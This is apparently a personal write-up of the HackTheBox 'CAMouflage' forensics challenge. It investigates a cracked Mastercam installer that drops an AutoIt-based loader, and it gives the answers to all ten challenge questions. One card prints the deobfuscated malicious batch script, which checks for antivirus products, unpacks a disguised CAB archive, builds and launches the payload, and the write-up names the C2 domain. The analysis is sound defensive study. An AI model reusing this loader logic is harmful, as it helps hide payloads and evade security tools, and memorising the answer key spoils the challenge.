---
layout: writeup
title: "CAMouflage — HTB Sherlock Writeup"
name: "CAMouflage"
category: "DFIR"
difficulty: "Easy"
platform: "HTB"
os: "Windows"
reading_time: 10
date: "2026-12-23 23:34:10 -05:00"
image: "/assets/images/writeups/camouflage/camouflage.png"
description: "An in-depth investigation of the CAMouflage sherlock from HackTheBox (HTB)"

#stuff
summary: "A newly launched campaign has been detected targeting multiple users utilizing cracked applications. We received an alert indicating unusual behavior from one of our user’s laptops and performed an initial triage. Your task is to conduct a deep dive investigation to determine the root cause and extent of the incident."

#stuff
overview_title: "Blind Analysis"
overview:
  - |
    Since the attack has something to do with cracked applications, I thought that we could find important stuff in the user's downloads history. I first started by going to the CAMouflage folder and renaming the C folder to logs, then i ran the command `kape --module !ezparser --msource logs --mdest outputs`. Then I navigated to outputs\SQLDatabases and opened the browsing history and the downloads csv files in TimelineExplorer. We can see that the user was looking for masterCam x9 full crack. In the chromium_downloads csv, we can see that the user downloaded a zip file called **Download Mastercam X9 Full Crack Pc.7z**. After correlating this info with the sherlock's overview saying a campaign is utilizing cracked applications, I decided that this had to be part of the attack.
  - |
    I opened the MFT.csv file and tried looking for the zip the user downloaded to see if there were any other files extracted other than the application. The only thing I saw was the prefetch file of the mastercam application which told us that the user probably deleted the archive and the executable. SO I decided to look through usnjournal.csv. I looked for mastercam by filtering for the name and saw that the executable was created at 18:33:58 (likely by extraction) so I decided to filter for other file creates around that timeframe for any other dropped files but there was none, then I thought that the files being dropped for persistence and the overall attack probably started after the user executed the application. And since I remembered seeing the prefetch of the application before, I knew that the file was executed atleast once. So I opened the prefetch.csv file and looked up mastercam. I saw that it was executed twice, the first time was on 18:34:19 and the second time on 18:35:47. Then I checked its Files Loaded coloumn and found ~10 files whose extension is wp5 and also I found cmd.exe meaning some code probably ran. Then I checked mft.csv and saw that all those files were created at the exact same time, about 6 seconds after the application was first executed. And after some time we see a file called mysql.wp5.bat being created and interestingly, it has the same **exact number of bytes as mysql.wp5 (a file likely dropped by mastercam).** After seeing that, I assumed that mastercam ran some batch code to duplicate mysql.wp5 and rename the duplicated file to mysql.wp5.bat and then execute it using command prompt. After checking the Files Loaded coloumn of cmd.exe, I saw mysql.wp5.bat, meaning that the batch file was loaded by command prompt. After that, the next thing we see being created in mft.csv is tasklist.pf, findstr.pf, multiple files at the exact second, extrac32.pf, moscow.com, and choice.pf. So then I decided to look at the code of mysql.wp5.bat. The files we were given did not contain the bat file, but since it has the same exact amount of bytes as mysql.wp5, I thought that it was a duplicate of it and that the code was probably the same. The bat file seemed to be obfuscated and filled with useless stuff, so I started deobfuscating it. 

  - |
    This is the simplified explanation of the code: it looks for keywords related to antivirus applications, creates a folder called 448887, play.wp5 was extracted using this command /Y Play.wp5 *.*, moscow.com was created under 448887 by copying multiple files, k.a3x was created by copying the wp5 files, moscow.com is executed and k.a3x is passed as an arguement. Below is my findings and also the results of my deobfuscation

#stuff
side_notes:
  - |
    Mastercam x9 executed at 18:34:19, creates multiple wp5 files, and runs command prompt which was likely the cause of the bat creation.
  - |
    mysql.wp5.bat looks for antivirus related applications, extracts play.wp5, creates a folder called 448887, creates moscow.com by copying the files dropped by mastercam, creates k.a3x by copying the files extracted from play.wp5.
  - |
    mysql.wp5.bat runs moscow.com and passes k.a3x as an argument

#stuff
cards:
  card1:
    terminal_title: "Deobfuscation"
    terminal_label: "Cmd"
    terminal_code1: "type deobfuscated_mysql.wp5.bat"
    terminal_output1: |-
      set Ten=5 & set Ballet=X & set Adventures=n & set Subsection=m & set Focusing=B & set Loaded=F & set Municipal=P & set Of=x & set Wide=c & set Letting=y & set Closest=9 & set Stopping=o & set Generation=K & set Tent=z & set Fastest=w & set Wow=1 & set Attending=g & set Climb=h & set Yu=C & set Warranty=2 & set Expired=8 & set Warranties=V & set Climate=d & set Dropped=U & set Launch=H & set Decor=O & set Data=W & set Unsigned=/ & set Interactive=6 & set Digit=L & set Taylor=k & set Washington=f & set Minimum=b & set Assured=. & set Tu=3

      set oAPkKvaBlQaxyRaxdUooCTLzBRRQfXVtixj=Moscow.com
      set PWFtGNjfw=
      set yIpWXmEeJiPlXYAAmcMkIlfSPB=5

      tasklist | findstr /I "opssvc wrsa" & if not errorlevel 1 ping -n 192 127.0.0.1

      set /a Wing=448887

      tasklist | findstr "bdservicehost SophosHealth AvastUI AVGUI nsWscSvc ekrn" & if not errorlevel 1 set oAPkKvaBlQaxyRaxdUooCTLzBRRQfXVtixj=AutoIt3.exe & set PWFtGNjfw=.a3x & set yIpWXmEeJiPlXYAAmcMkIlfSPB=300

      md 448887

      extrac32 /Y Play.wp5 *.*

      set /p ="MZ" > 448887\Moscow.com <nul

      findstr /V "Surplus" Balls >> 448887\Moscow.com

      copy /b 448887\Moscow.com + Hell +  + Theology + Thanksgiving + Subsequently + AnalyzeMechanisms + Dawn + Draws + Appreciated + Investors 448887\Moscow.com

      cd 448887

      copy /b ..\Runner.wp5 + ..\Art.wp5 + ..\Gba.wp5 + ..\Romania.wp5 + ..\Refugees.wp5 + ..\Authorization.wp5 + ..\Lock.wp5 K.a3x

      start Moscow.com K.a3x

      cd ..

      choice /d n /t 300

  card2:
    card_title: "question 01"
    question: "based on forensic artifacts, at what precise timestamp did the user first execute the cracked app installer?"
    answer: "2025-06-21 18:34:19"
    explanation: |
                 After looking through the person's browsing history, we see that they tried to install Mastercam x9, we can also see that they downloaded the application if we look in their downloads history. We can go to the prefetch.csv file and look for the execution time of mastercam.
                 <img src="/assets/images/writeups/camouflage/mastercampf.png" loading="lazy">

  card3:
    card_title: "question 02"
    question: "when did the installer process terminate?"
    answer: "2025-06-21 18:36:52"
    explanation: |
                 For this question, I first thought the answer would be the time that the application finished downloading, but it can be found in the registry/BamDam__Windows_System32_config_SYSTEM.csv file.
                 <img src="/assets/images/writeups/camouflage/lastexectime.png" loading="lazy">

  card4:
    card_title: "question 03"
    question: "what was the first file dropped by the malware post-installation?"
    answer: "mysql.wp5"
    explanation: |
                 If we look in the files loaded coloumn of mastercam's prefetch file, we can see that it contained multiple wp5 files, and if we sort the contents of mft.csv by ascending time created and filter for the files created around the time that the application was executed. The first created file would be mysql.wp5
                 <img src="/assets/images/writeups/camouflage/mysqlwp5.png" loading="lazy">

  card5:
    card_title: "question 04"
    question: "what is the sha-256 hash of the .cab archive extracted during execution?"
    answer: "35efc15a41cf54a51703711e0b117b1899e4698bed1a4fdae638ebb7a3a190e0"
    explanation: |
                 If we deobfuscate the wp5.bat file, we will see this code: extrac32 /Y Play.wp5 *.*. Also at exactly the time that extrac32 was executed, 18:34:48, we could see 10+ files being created by checking the mft.csv file. This tells us that Play.wp5 is likely a .cab archive but has a wp5 extension to make it easy to miss. Now we can simply upload that file to virustotal and get the sha-256. Or if we are using Linux, we could run sha256sum path/to/Play.wp5

  card6:
    card_title: "question 05"
    question: "what command did the malware use to extract content files from that .cab file?"
    answer: "extrac32 /y play.wp5 *.*"
    terminal_label: "Cmd"
    terminal_code1: "type deobfuscated_mysql.wp5.bat |findstr /i extrac32"
    terminal_output1: |-
      extrac32 /Y Play.wp5 *.*

  card7:
    card_title: "question 06"
    question: "during execution, the malware performed av/edr checks. how many security product-related strings did it search for in memory or processes?"
    answer: "6"
    explanation: |
                 If we look at my deobfuscated code above, we can go to the line where this happened and count the number of items searched for.

  card8:
    card_title: "question 07"
    question: "after the batch file was executed, what was the name of the process that ran?"
    answer: "moscow.com"
    explanation: |
                 At the end of the batch file, we can see the command start moscow.com k.a3x. This command runs moscow.com and passes k.a3x as a parameter/argument.

  card9:
    card_title: "question 08"
    question: "what is the original name for that process?"
    answer: "autoit3.exe"
    explanation: |
                 If we upload moscow.com in virustotal, we can see its other name.
                 <img src="/assets/images/writeups/camouflage/autoit3.png" loading="lazy"> 

  card10:
    card_title: "question 09"
    question: "what is the sha-256 hash of the file loaded by the above identified process?"
    answer: "2b3d1561b9ae7fa2bd3f09dee28a327b5647a908113945cd2a943134822d18d0"
    explanation: |
                 The log files given to us did not include the k.ax3 file. But if we look in the batch file, we can see that it was created by going to the 448887 directory and running the command `copy /b ..\Runner.wp5 + ..\Art.wp5 + ..\Gba.wp5 + ..\Romania.wp5 + ..\Refugees.wp5 + ..\Authorization.wp5 + ..\Lock.wp5 K.a3x`. So If we do the same thing we should end up with the same file. Then we can either upload that new file into virustotal as previously done. If using Linux, you could also try running the command sha256sum path/to/k.a3x.

  card11:
    card_title: "question 10"
    question: "what is the c2 domain name address contacted by the malware?"
    answer: "crowfza.xyz"
    explanation: |
                 If we upload k.a3x in virustotal and go to the community tab, we can see a comment by noobbot that tells us the C2 domain. We can verify that by running moscow.com k.a3x in a sandbox and look through the network logs for any domains contacted.
  
#stuff
notes:
  - |
    T1036 – Masquerading: An attacker disguises malicious files or processes as legitimate software to avoid detection.
  - |
    T1059.003 – Windows Command Shell: Execution of malicious commands through Windows batch files or the command prompt.
  - |
    T1027 – Obfuscated Files or Information: An attacker obfuscates malicious code to make analysis and detection more difficult.
  - |
    T1057 – Process Discovery: An attacker or malware enumerates running processes to identify applications and security products.
  - |
    T1204.002 – Malicious File: A victim executes a malicious file disguised as legitimate software.

#stuff
configure:
  prompt: "c:\\htb\\sherlocks\\CAMouflage\\outputs>"

#<img src="/assets/images/writeups/camouflage/brutus.png" loading="lazy">
---
{% include writeup-data.html %}
